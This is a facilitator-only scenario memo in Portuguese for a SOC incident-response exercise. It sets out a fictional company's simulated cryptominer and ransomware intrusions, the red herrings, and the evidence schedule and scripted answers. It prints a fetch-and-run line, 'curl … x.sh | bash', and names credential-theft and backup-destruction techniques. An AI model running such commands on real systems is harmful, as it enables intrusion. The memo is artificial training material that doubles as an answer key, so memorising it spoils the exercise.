---
id: d5-historia-completa
day: 5
type: memo
source: Facilitador
title: HISTÓRIA COMPLETA: ataque, evidências, ruído e dia da descoberta (só facilitador)
tag: adminonly
adminOnly: true
---
# História completa do exercício (só facilitador)

**Não compartilhe com os jogadores.** Este documento reúne o ataque inteiro, as evidências de cada fase, o que é ruído e em que dia cada coisa pode ser descoberta.

## 1. Resumo em um parágrafo

A Atlântica Logística (850 funcionários, 612 servidores e estações) está em semana de pico. Dois atores atuam ao mesmo tempo, sem ligação entre si. O **Ator A** é um minerador oportunista que entrou pelo Jenkins via Log4Shell em 29/10 e deixou a CPU em 100%: barulhento, simples e fácil de resolver. O **Ator B** é um afiliado de ransomware que sequestrou a sessão VPN de um analista de Logística (Citrix Bleed, CVE-2023-4966), entrou de madrugada, roubou credenciais, tirou 48 GB de dados, destruiu os backups e deixou uma GPO programada para criptografar tudo em **07/11 às 03:00**. O exercício testa se a equipe para no minerador (alerta mais alto) ou segue o fio mais fraco até o ransomware.

## 2. Os personagens

- **jsilva:** João Silva, analista de Logística; de folga em 03/11, trabalha na estação wks-log-0188 e nunca acessa a de colegas. Tem a conta usada no acesso inicial.
- **rsouza:** usuária legítima da estação wks-log-0231 (o pivô); não usa a estação à noite.
- **adm.rcosta:** administrador de domínio (Ricardo Costa), embarcado na noite de 04/11 sem acesso à rede até 07/11. Suas credenciais foram roubadas.
- **svc_backup:** conta de serviço do Veeam, vulnerável a Kerberoasting.
- **MSP (QRadar):** monitora o SOC no horário comercial e tem regras de supressão automática.
- **CISO e diretoria:** pressionam por "nenhuma parada".

## 3. Ator A: o minerador (distração)

- **29/10 09:12:** Log4Shell (CVE-2021-44228) no `jenkins-ci01` a partir de 192.0.2.60.
- **29/10 09:14:** `java` abre `/bin/sh`, que executa `curl http://192.0.2.88:8080/x.sh | bash`.
- **29/10 09:16:** persistência por crontab (`*/10 * * * *` em `/var/tmp/.cache/kworker.sh`).
- **29/10 a 03/11:** CPU 100%, conexão ao pool de mineração (porta 3333).
- **03/11 13:52:** chamado do NOC por CPU. **13:58:** detecção High do Falcon.
- Impacto: baixo (sem movimentação lateral, sem dados). Pode ser resolvido no Dia 1.

**Onde ver:** `d1-falcon-detections`, `d1-fw-network`, `d1-tomcat-access`, `d1-news-log4shell`; extras `d1-shot-jenkins-cpu` e `d1-shot-jenkins-tree`.

## 4. Ator B: o ransomware, fase a fase

| Fase | Quando | O que o atacante faz | Onde está a evidência |
|---|---|---|---|
| 1. Acesso inicial | 02/11 23:41 a 03/11 02:14 | Explora o NetScaler (CVE-2023-4966), rouba o token da sessão 18423 (jsilva) e a reutiliza **sem LOGIN**, a partir de 198.51.100.77 (NL) | `d2-netscaler`, `d2-shot-splunk-vpn`, `d2-shot-ns-sessions` |
| 2. Pivô | 03/11 02:19 | RDP em `wks-log-0231`, vindo do pool VPN, máquina `DESKTOP-9QX2T1L` | `d2-wineventlog` |
| 3. Reconhecimento | 03/11 02:23 a 02:50 | whoami, nltest, net group, AdFind (como ntupd.exe) e SharpHound (como svchelper.exe) | `d2-falcon-processtree`, `d2-falcon-json`, `d1-falcon-detections` (Low) |
| 4. Persistência | 04/11 01:33 e 01:50 | Reusa a sessão e instala AnyDesk como serviço (C2 auxiliar 192.0.2.45) | `d2-anydesk-politica`, `d2-shot-anydesk` |
| 5. Credenciais | 05/11 02:30 a 03:41 | Dump do LSASS (comsvcs.dll), Kerberoasting (9 tickets RC4 em 9 s), pass-the-hash como adm.rcosta no `dc01`, NTDS.dit | `d3-kerberos`, `d3-falcon-detections`, `d3-shot-falcon-tree`, `d3-shot-ad-logons` |
| 6. Exfiltração | 05/11 22:10 a 06/11 00:50 | ~48 GB do `fs01` com rclone renomeado (`svcsync.exe`) para 198.51.100.200 | `d3-egress`, `d3-shot-splunk-egress` |
| 7. Destruição de recuperação | 06/11 01:25 a 02:20 | Veeam (porta 9401, CVE-2023-27532), apaga jobs, repositório e restore points, shadow copies, tenta parar o EDR | `d4-veeam`, `d4-falcon-destruct`, `d4-shot-veeam` |
| 8. Preparação da detonação | 06/11 02:38 a 02:48 | GPO "Windows Update Policy" no domínio, `upd.exe` no SYSVOL, tarefa para **07/11 03:00** | `d4-gpo`, `d4-shot-gpo`, `d4-shot-falcon-host` |
| 9. Detonação | 07/11 03:00 | `upd.exe --all --silent` em 612 hosts | desfecho (Dia 5) |

## 5. Ruído (não é o ataque)

- **Nessus** (`svc_nessus`, 10.20.9.5): scan de madrugada, gera port scan, falhas de logon e detecção de credencial no Falcon (falso positivo).
- **Pentest autorizado** (`d3-pentest`, `d3-pentest-fw`): tráfego e logons de origem externa documentados em contrato.
- **SCCM / PowerShell** (`d3-sccm-powershell`): scripts administrativos legítimos.
- **Brute force de RDP** (`d2-rdp-bruteforce`): internet aberta, sem sucesso, sem relação.
- **Phishing** (`d2-phish`, `d2-shot-mail`): campanha bloqueada quase toda, sem ligação com o pivô.
- **Kaseya (retrospectiva)** (`d3-news-kaseya`): notícia antiga sobre MSP; só contexto.
- **RH / desligamento** (`d3-rh-desligamento`): pessoa desligada, sem relação.
- **uTorrent** em `wks-fin-0112`: PUP inofensivo (Info).
- **IOC 192.0.2.250** citado em redes sociais: falso positivo.
- **Backup legítimo** para 203.0.113.150: aparece ao lado da exfiltração real; a diferença é o destino nunca visto.
- **PISTA FALSA CARA: agente do CRM** (`d2-ioc-feed`, offense 1033, `d2-beacon-dns`). A estação `wks-com-0066` (usuária `tlemos`) conversa a cada ~60 s com `crm-sync.salesportal.example` (203.0.113.88), que consta em um feed de IOCs de 2023 com confiança média. Parece beacon de C2, mas é o agente SalesPortal (CAB-2291), ativo desde **15/10**, antes de qualquer ataque, e assinado pelo fornecedor. Quem isola, bloqueia o IP ou desabilita a conta perde um dia de vendas (chamado `d3-br-chamado-comercial`) e conta como ação prejudicial. Quem olha a data da primeira ocorrência (15/10) e pergunta ao Comercial descobre. Respostas prontas: Comercial e MSP.

## 6. Em que dia dá para descobrir o quê

- **Dia 1:** o minerador completo. Sinais fracos do Ator B: offense 1023 fechada por regra, whoami/nltest Low em `wks-log-0231`. **Dá para desconfiar, não para provar.**
- **Dia 2:** o acesso inicial inteiro (sessão sem LOGIN, RDP de madrugada, AnyDesk, DESKTOP-9QX2T1L). **É o dia em que dá para descobrir o Ator B por completo**, e a janela ideal de contenção.
- **Dia 3:** credenciais roubadas, admin comprometido e a exfiltração de 48 GB. Dá para reconstruir toda a cadeia até aqui.
- **Dia 4:** backups destruídos, GPO e horário da detonação. **Última chance de impedir a criptografia.**
- **Dia 5:** desfecho. Depende do caminho de cada equipe.

**Descobrir tudo** é possível já no fim do Dia 2 (o que e como), no Dia 3 (impacto) e no Dia 4 (prazo). Equipes que ligam os pontos cedo sabem o fim da história antes que ela aconteça.

## 7. Dicas de condução

- **Volume:** os logs principais têm de 1.000 a 2.800 linhas (o filtro aceita vários termos, `a|b` e `-termo`). A pergunta que separa quem acha de quem não acha é como filtrar.
- **Comunicação de crise:** a partir do Dia 3 a equipe escreve ao Jurídico/DPO e à diretoria; a partir do Dia 4, a nota pública. Avalie na aba Comunicação.
- Nunca diga que há "dois atacantes". Se perguntarem, devolva: "o que os logs mostram?".
- Ligue o painel **Ao vivo** e observe quem abriu o minerador e quem abriu a VPN.
- Envie a dica do dia só depois do tempo indicado no Roteiro.
- Use os prints extras como resposta a pedidos específicos (veja a lista abaixo).

## 8. Prints sob pedido (extras)

Libere em **Pedidos** quando a equipe pedir o assunto correspondente (use o botão de liberar documento):

- **"CPU do Jenkins / monitoramento"** → `d1-shot-jenkins-cpu`
- **"Processos do Jenkins / quem executou o curl"** → `d1-shot-jenkins-tree`
- **"Detalhe da offense de VPN / por que foi fechada"** → `d2-shot-qradar-1023`
- **"Sessões do NetScaler / de onde veio a sessão"** → `d2-shot-ns-sessions`
- **"Software instalado na estação / AnyDesk"** → `d2-shot-anydesk`
- **"E-mails / phishing"** (ruído) → `d2-shot-mail`
- **"Logons do administrador no DC"** → `d3-shot-ad-logons`
- **"Console do Veeam"** → `d4-shot-veeam`
- **"Detalhe da GPO"** → `d4-shot-gpo`

## 9. Duas publicações por dia (10:00 e 18:00)

A onda 1 sai às 10:00 e a onda 2 às 18:00. Entre as duas, a equipe pode **pedir** evidências e consultar pessoas (seção 11), e você libera na hora.

### Dia 1 · Terça, 03/11

**Onda 1 · 10:00 (manhã)**: Passagem de turno, boletim, briefing, ticket do NOC, notícia do Log4Shell e detecções do Falcon.
- `d1-boletim`: Boletim do Dia 1: terça-feira, 03/11
- `d1-briefing`: Dossiê do caso — Atlântica Logística S.A.
- `d1-catalogo`: Catálogo de fontes de log disponíveis
- `d1-falcon-detections`: Exportação de detecções (28/10 a 03/11)
- `d1-news-log4shell`: Log4Shell completa cinco anos e ainda alimenta botnets de mineração de Monero
- `d1-passagem`: Passagem de turno: noite de 02/11 para 03/11
- `d1-ticket`: INC0048213 — Alta CPU em jenkins-ci01

**Onda 2 · 18:00 (tarde)**: Tweet do setor, ruído (Nessus), offenses do QRadar, firewall, Tomcat e o chamado do fornecedor do WMS.
- `d1-chamado-wms`: CHAMADO INC-4388: Fornecedor WMS pede que o Jenkins não seja desligado
- `d1-fw-network`: FortiGate: tráfego de jenkins-ci01 e portas de mineração
- `d1-nessus-schedule`: Calendário de varreduras do Nessus (novembro)
- `d1-news-noise`: Backdoor no xz Utils (CVE-2024-3094) volta ao noticiário após novo estudo acadêmico
- `d1-qradar-offenses`: Lista de offenses (28/10 a 03/11)
- `d1-tomcat-access`: jenkins-ci01: Tomcat access log e catalina.out (28/10 a 03/11)
- `d1-tw-setor`: Timeline: o que se comenta sobre o setor logístico (01 e 02/11)

### Dia 2 · Quarta, 04/11

**Onda 1 · 10:00 (manhã)**: Passagem de turno, boletim, notícias e tweet do Citrix, diretório, offenses e o chamado da Logística.
- `d2-boletim`: Boletim do Dia 2: quarta-feira, 04/11
- `d2-chamado-logistica`: CHAMADO INC-4415: Gerente de Logística pede estabilidade da VPN
- `d2-diretorio`: Diretório de contas relevantes e rotinas normais
- `d2-ioc-feed`: Feed de IOCs recomendados para bloqueio (atualização 04/11 06:00)
- `d2-news-citrix`: Citrix Bleed (CVE-2023-4966): sessões do NetScaler roubadas contornam MFA e alimentam ransomware
- `d2-news-setor`: Setor logístico lidera ataques de ransomware no 3º trimestre; centros de distribuição são alvo
- `d2-passagem`: Passagem de turno: noite de 03/11 para 04/11
- `d2-phish`: Comunicado: campanha de phishing "Boleto em atraso" bloqueada
- `d2-qradar-offenses`: Offenses abertas em 03/11 e 04/11
- `d2-tw-citrix`: Timeline: pesquisadores discutem a CVE-2023-4966 (Citrix Bleed) e IOCs

**Onda 2 · 18:00 (tarde)**: Janela do MSP, política de acesso remoto, logs de NetScaler, Windows e Falcon e o chamado do Financeiro (a folha).
- `d2-anydesk-politica`: Política de ferramentas de acesso remoto autorizadas
- `d2-beacon-dns`: Proxy: conexões periódicas de wks-com-0066 para crm-sync.salesportal.example (resumo por hora)
- `d2-chamado-folha`: CHAMADO INC-4421: Financeiro pede liberação urgente da VPN para a folha
- `d2-falcon-json`: Event search (JSON bruto): wks-log-0231, 03/11 02:15 a 02:50
- `d2-falcon-processtree`: Telemetria de processos e rede: wks-log-0231
- `d2-msp-janela`: Aviso de janela de manutenção do MSP: 04/11 das 00:30 às 03:00
- `d2-netscaler`: NetScaler ns-gw01: sessões VPN e requisições HTTP (02/11 a 04/11)
- `d2-rdp-bruteforce`: FortiGate: negações de RDP vindas da internet (amostra)
- `d2-shot-splunk-vpn`: Print: acessos de VPN fora do Brasil (NetScaler)
- `d2-wineventlog`: Windows Security: wks-log-0231 e dc01 (03/11 02:00 a 04/11 02:30)

### Dia 3 · Quinta, 05/11

**Onda 1 · 10:00 (manhã)**: Passagem de turno, pressão da diretoria, CTI, detecções, offenses e o chamado do cliente.
- `d3-boletim`: Boletim do Dia 3: quinta-feira, 05/11
- `d3-chamado-cliente`: CHAMADO INC-4450: Cliente Rede Verde exige continuidade total
- `d3-falcon-detections`: Detecções de 05/11 (estações e servidores)
- `d3-news-kaseya`: Retrospectiva: o ataque à cadeia de suprimentos da Kaseya (CVE-2021-30116) e o risco dos MSPs
- `d3-news-obsidiantide`: Alerta: grupo "ObsidianTide" apaga backups do Veeam e implanta ransomware via GPO
- `d3-passagem`: Passagem de turno: noite de 04/11 para 05/11
- `d3-pressao`: Comunicado da diretoria: "nenhuma parada nos CDs até 10/12"
- `d3-qradar-offenses`: Offenses abertas em 05/11 e madrugada de 06/11
- `d3-rh-desligamento`: Comunicado: desligamentos de outubro e desativação de contas
- `d3-tw-empresa`: Timeline: menções à Atlântica Logística (04 e 05/11)

**Onda 2 · 18:00 (tarde)**: Kerberos, saída de dados, eventos brutos, caça, prints e o chamado da usuária da estação.
- `d3-chamado-rsouza`: CHAMADO INC-4457: Usuária de Logística relata lentidão e ícone estranho
- `d3-egress`: FortiGate: maiores volumes de saída (05/11 20:00 a 06/11 06:00)
- `d3-kerberos`: Kerberos e logons no dc01 (05/11 02:00 a 04:00)
- `d3-pentest`: Teste de intrusão externo autorizado: 04/11, 14h às 19h
- `d3-pentest-fw`: FortiGate: varredura de IP externo 192.0.2.150 (04/11, 14h a 19h)
- `d3-qradar-events`: Eventos brutos (LEEF/CEF) das offenses 1041 e 1044
- `d3-sccm-powershell`: PowerShell codificado executado por svc_sccm (03/11, terça)
- `d3-shot-falcon-detections`: Print: console de detecções (05/11)
- `d3-shot-falcon-tree`: Print: árvore de processos de wks-log-0231
- `d3-shot-qradar`: Print: lista de offenses (03/11 a 06/11)
- `d3-shot-splunk-egress`: Print: maiores volumes de saída de dados
- `d3-splunk-hunt`: Buscas de caça (hunting) e resultados: origens raras e horários de admin

### Dia 4 · Sexta, 06/11

**Onda 1 · 10:00 (manhã)**: Passagem de turno, sala de crise, inteligência de ameaças, offenses, Falcon de madrugada e o aviso da Infra.
- `d4-boletim`: Boletim do Dia 4: sexta-feira, 06/11
- `d4-chamado-ti`: CHAMADO INC-4480: Infra alerta sobre efeitos de rotacionar credenciais
- `d4-falcon-destruct`: Detecções de 06/11 (madrugada): destruição de recuperação e adulteração do EDR
- `d4-passagem`: Passagem de turno: noite de 05/11 para 06/11
- `d4-qradar-offenses`: Offenses de 06/11
- `d4-tw-cti`: Timeline: grupo ObsidianTide e janela de detonação (06/11)
- `d4-warroom`: Sala de crise — pauta de 06/11

**Onda 2 · 18:00 (tarde)**: Veeam, GPO/SYSVOL, página do host e o chamado do CEO.
- `d4-chamado-ceo`: CHAMADO INC-4492: CEO exige aprovação antes de qualquer parada
- `d4-gpo`: Active Directory: alterações de GPO e arquivos no SYSVOL (06/11)
- `d4-shot-falcon-host`: Print: página do host wks-log-0231 (ação de contenção)
- `d4-veeam`: Veeam B&R (veeam01): atividade em 06/11 de 01:00 a 02:30

## 10. Passagem de turno e chamados do negócio

As **passagens de turno** (modelo para a equipe copiar) chegam às 10:00 e resumem a noite anterior: itens abertos, fechados, janelas e pendências. Elas trazem o que o SOC viu, sem conclusões.

- `d1-passagem`: Passagem de turno: noite de 02/11 para 03/11
- `d2-passagem`: Passagem de turno: noite de 03/11 para 04/11
- `d3-passagem`: Passagem de turno: noite de 04/11 para 05/11
- `d4-passagem`: Passagem de turno: noite de 05/11 para 06/11

Os **chamados do negócio** criam o custo de conter (derrubar VPN, isolar estação, rotacionar credenciais):

- `d1-chamado-wms`: CHAMADO INC-4388: Fornecedor WMS pede que o Jenkins não seja desligado
- `d2-chamado-folha`: CHAMADO INC-4421: Financeiro pede liberação urgente da VPN para a folha
- `d2-chamado-logistica`: CHAMADO INC-4415: Gerente de Logística pede estabilidade da VPN
- `d3-chamado-cliente`: CHAMADO INC-4450: Cliente Rede Verde exige continuidade total
- `d3-chamado-rsouza`: CHAMADO INC-4457: Usuária de Logística relata lentidão e ícone estranho
- `d4-chamado-ceo`: CHAMADO INC-4492: CEO exige aprovação antes de qualquer parada
- `d4-chamado-ti`: CHAMADO INC-4480: Infra alerta sobre efeitos de rotacionar credenciais

Consequências liberadas pelas Ramificações quando a equipe toma a ação:

- Encerrar todas as sessões VPN até o Dia 2 → `d3-br-chamado-vpn`
- Isolar a estação de pivô até o Dia 3 → `d4-br-chamado-estacao`
- Resetar a krbtgt até o Dia 3 → `d4-br-chamado-krbtgt`
- Agir contra a pista falsa do CRM (wks-com-0066, tlemos ou 203.0.113.88) até o Dia 2 → `d3-br-chamado-comercial`

## 11. Quem a equipe pode consultar (respostas prontas)

Na aba **Pedidos** o jogador escolhe com quem quer falar. O painel sugere a resposta e a evidência abaixo; você pode editar antes de enviar.

### Plataforma (Splunk / QRadar / Falcon)
Pedido de log, consulta ou print de console. Informe fonte, host/usuário/IP e janela de tempo.

- **Árvore de processos do Jenkins** (a partir do Dia 1): Print do Falcon com a árvore de processos de jenkins-ci01. *Libera: `d1-shot-jenkins-tree`.*
- **Logons de adm.rcosta no dc01** (a partir do Dia 3): Print do Splunk com os eventos 4624 e 4672 de adm.rcosta em dc01. *Libera: `d3-shot-ad-logons`.*

### Marcos Teixeira
Ex-analista de infraestrutura (saiu há 4 meses, atende por mensagem). Conhece a arquitetura e as exceções que nunca foram documentadas. Responde o que sabia ao sair.

- **AnyDesk é homologado?** (a partir do Dia 2): Nunca homologamos AnyDesk. O MSP usa um agente próprio de gerenciamento remoto, e não é o AnyDesk. Se aparece AnyDesk, alguém instalou por fora. Te mando o que o Falcon mostra de aplicações na estação. *Libera: `d2-shot-anydesk`.*
- **Estado do NetScaler / patch** (a partir do Dia 2): O NetScaler estava na versão de maio. O patch de outubro foi adiado duas vezes por causa do pico, e o ticket de mudança ficou aberto. Nunca ninguém derrubou as sessões depois de patchar, porque "não dá tempo". Mando o print das sessões ativas. *Libera: `d2-shot-ns-sessions`.*
- **Como o Jenkins é exposto** (a partir do Dia 1): O Jenkins foi publicado no FortiGate (regra Publicacao-Jenkins, porta 8443) para o fornecedor do WMS. Está na versão antiga e com Log4j 2.14. Estava na lista de patch, mas depende de janela do fornecedor.
- **Como o admin de domínio trabalha** (a partir do Dia 3): O Ricardo só usa a `wks-ti-0007` e sempre por RDP de salto. Ele nunca usa estação de Logística e nunca fez logon em máquinas com nome que não seja do padrão da empresa.
- **Contas de serviço e senhas** (a partir do Dia 3): Várias contas de serviço têm senha antiga. A `svc_backup` não muda desde 2022 e tem SPN registrado. Era para termos migrado para gMSA, mas ficou para depois.
- **Como está o Veeam** (a partir do Dia 4): O Veeam estava sem o patch do 27532. O console só aceita a `svc_backup`. Há cópia offsite em bucket com object lock de 14 dias, mas a chave fica salva no Veeam. Te mando um print do console do que sobrou. *Libera: `d4-shot-veeam`.*
- **Processo de mudança de GPO** (a partir do Dia 4): Toda GPO nova passa por ticket e CAB, e a nossa convenção é o prefixo "GPO-". Se há uma sem prefixo e sem ticket, ninguém da equipe criou. Te mando o print da que está no domínio. *Libera: `d4-shot-gpo`.*
- **Quando foi o último reset da krbtgt** (a partir do Dia 3): A krbtgt nunca foi resetada desde a migração do AD, em 2021.
- **Por que o EDR está só em detecção na Logística** (a partir do Dia 3): O grupo da Logística ficou em detect-only por causa de um falso positivo com o cliente do WMS. Era para ser temporário.
- **SalesPortal / wks-com-0066** (a partir do Dia 2): Isso entrou depois que eu saí. Pergunta ao Comercial ou procura a mudança no CAB.

### Camila Torres (RH)
Recursos Humanos. Escalas, folgas, viagens e desligamentos.

- **Onde estava o jsilva** (a partir do Dia 2): João Silva estava de folga na terça (03/11). Último ponto dele: 02/11 às 17:58. Voltou hoje (04/11) às 08:05. Ele não viajou.
- **Onde está o Ricardo Costa** (a partir do Dia 3): Ricardo embarcou na noite de 04/11 para Lisboa. Está em voo até a manhã de 05/11 e depois em agenda externa até 07/11. Ele não tem acesso à rede da empresa nesse período.
- **Há algum desligamento recente** (a partir do Dia 3): Houve um desligamento do Financeiro (sem acesso a TI ou Logística) em 30/10. A conta foi desativada no mesmo dia.

### Diego (plantão do MSP)
Provedor de serviços gerenciados do SOC. Regras do SIEM, janelas de manutenção e integrações de log.

- **Por que a offense 1023 foi fechada** (a partir do Dia 1): A regra FP-GeoIP-Tuning-07 fecha alertas de VPN de país atípico para quem está na lista de viajantes MSP-TRAVEL-2025. O jsilva está nessa lista desde dezembro do ano passado e ninguém tirou. Te mando o detalhe da offense. *Libera: `d2-shot-qradar-1023`.*
- **Janela de manutenção do MSP** (a partir do Dia 2): A janela foi de 00:30 a 03:00 de 04/11, para atualização de agentes do Falcon e QRadar. Os agentes reiniciaram entre 01:00 e 01:20. Não instalamos AnyDesk nem nada parecido.
- **O Veeam manda log para o QRadar?** (a partir do Dia 4): Não. O Veeam B&R nunca foi integrado ao QRadar, só ao Splunk. Por isso o SIEM não viu nada dele.
- **Campanha de phishing do dia** (a partir do Dia 2): Foi uma campanha de "holerite" e "senha expirando". 79 destinatários em quarentena e 3 usuários receberam. Um clique foi tratado. *Libera: `d2-shot-mail`.*
- **Confiança do feed de IOCs** (a partir do Dia 2): Os indicadores de confiança média são recomendação do fornecedor, e o MSP não valida um por um. Esse IP é de 2023. Quem decide bloquear é a Atlântica.

### Inês (NOC)
Monitoramento de infraestrutura. Gráficos de CPU, disco, rede e disponibilidade.

- **Histórico de CPU do Jenkins** (a partir do Dia 1): A CPU subiu em 29/10 por volta das 09:15 e nunca mais baixou. Ninguém abriu chamado antes porque "build é pesado". Te mando o gráfico de 7 dias. *Libera: `d1-shot-jenkins-cpu`.*

### Lúcia (Service Desk)
Atendimento a usuários. Chamados de usuários e o que foi instalado ou pedido.

- **Chamado INC-4410** (a partir do Dia 2): A Rita relatou que o ícone do AnyDesk apareceu na bandeja. Ela não tem privilégio de instalar. O suporte nunca instalou AnyDesk nessa máquina. Deixamos a estação ligada à noite para atualizações.
- **Chamados de VPN do dia** (a partir do Dia 2): Só reclamações de lentidão. Nenhum usuário relatou perda de acesso ou token inesperado.

### Beatriz Lemos (Comercial)
Diretora Comercial. Ferramentas e rotina do Comercial.

- **O que é o SalesPortal / wks-com-0066** (a partir do Dia 2): É o CRM novo do Comercial, aprovado pelo CAB em outubro (CAB-2291) e instalado pelo SCCM em 18 estações. Te mando a ficha de homologação. *Libera: `d2-br-salesportal`.*
- **Impacto de bloquear o CRM** (a partir do Dia 2): Sem o CRM, 18 pessoas não registram pedidos nem cotações. A Rede Verde cobra retorno hoje. Por favor, avisem antes.

### Paulo Mendes (Logística)
Gerente de Logística. Impacto no negócio e quem usa cada estação.

- **Quem usa a wks-log-0231** (a partir do Dia 2): É da Rita Souza, no CD de Santos, das 8h às 18h. Ela emite os manifestos. Sem a máquina, ela fica parada.
- **Impacto de derrubar a VPN ou isolar estações** (a partir do Dia 2): 120 pessoas dependem da VPN nos CDs e transportadoras. Cada hora sem acesso são caminhões parados nas docas. Prefiro que avisem antes, mas se for necessário, eu seguro a operação por no máximo 1 hora.
